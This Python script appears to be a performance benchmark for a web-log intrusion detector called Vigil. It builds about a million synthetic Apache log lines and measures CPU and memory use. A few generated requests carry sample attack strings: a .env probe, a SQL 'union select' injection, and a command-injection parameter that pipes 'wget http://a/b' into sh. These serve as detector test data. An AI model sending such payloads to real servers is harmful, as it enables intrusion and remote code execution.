#!/usr/bin/env python3
"""CPU + memory of Vigil on N realistic lines (mixed sites, many visitors, a few attacks)."""
import os, sys, time, random, tempfile, resource
root = tempfile.mkdtemp(prefix="bwload-")
os.environ.update(BULWARK_ETC=root, BULWARK_LIB=root, BULWARK_LOG=root, BULWARK_APP=root, BULWARK_TEST="1")
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))
import bulwark as b
N = int(sys.argv[1]) if len(sys.argv) > 1 else 1000000
random.seed(7)
sites = ["site%d.example.com" % i for i in range(800)]
paths = ["/", "/post/{n}/", "/wp-content/themes/a/style.css", "/wp-content/uploads/2026/12/{n}.jpg", "/product/{w}-{n}",
         "/wp-admin/admin-ajax.php", "/search?q={w}", "/api/items?page={n}", "/wp-login.php", "/feed/", "/js/app.{h}.js"]
UA = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/135.0 Safari/537.36",
      "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) Safari/604.1", "Googlebot/2.1", "python-requests/2.31"]
t0 = int(time.time()) - 3600
lines = []
for i in range(N):
    p = random.choice(paths).replace("{n}", str(random.randint(1, 99999))).replace("{w}", random.choice(["red", "shoe", "x"])).replace("{h}", "%08x" % random.getrandbits(32))
    if i % 5000 == 0:
        p = random.choice(["/.env", "/index.php?id=1%20union%20select%201", "/?cmd=wget%20http://a/b|sh"])
    ip = "%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255), random.randint(0, 255), random.randint(1, 254)) if i % 3 else "203.0.113.%d" % (i % 250)
    ts = time.strftime("%d/%b/%Y:%H:%M:%S +0800", time.localtime(t0 + i * 3600 // N))
    lines.append((random.choice(sites), '%s - - [%s] "GET %s HTTP/1.1" 200 512 "-" "%s"' % (ip, ts, p, random.choice(UA))))
rss0 = b.rss_mb()
st = b.Store(root + "/b.db")
v = b.Vigil(st, b.load_conf())
r0 = resource.getrusage(resource.RUSAGE_SELF)
w0 = time.time()
for i, (s, l) in enumerate(lines):
    v.handle(s, "/x/" + s, l, "apache", 0)
    if i % 20000 == 19999:          # like one 30-second read on a busy server
        st.flush()
        v.forget_idle(t0 + i * 3600 // N)
st.flush()
r1 = resource.getrusage(resource.RUSAGE_SELF)
cpu = (r1.ru_utime - r0.ru_utime) + (r1.ru_stime - r0.ru_stime)
print("lines %s  cpu %.1fs  (%.0f lines/s)  wall %.1fs  maxRSS %d MB  visitors in memory %d  events %d  checks %d" % (
    "{:,}".format(N), cpu, N / cpu, time.time() - w0, r1.ru_maxrss // 1024, len(v.v),
    st.q("SELECT COUNT(*) FROM events")[0][0], st.q("SELECT COUNT(*) FROM checks")[0][0]))
print("RAM used by Vigil itself: about %d MB (RSS %d MB before, %d MB after)" % (b.rss_mb() - rss0, rss0, b.rss_mb()))
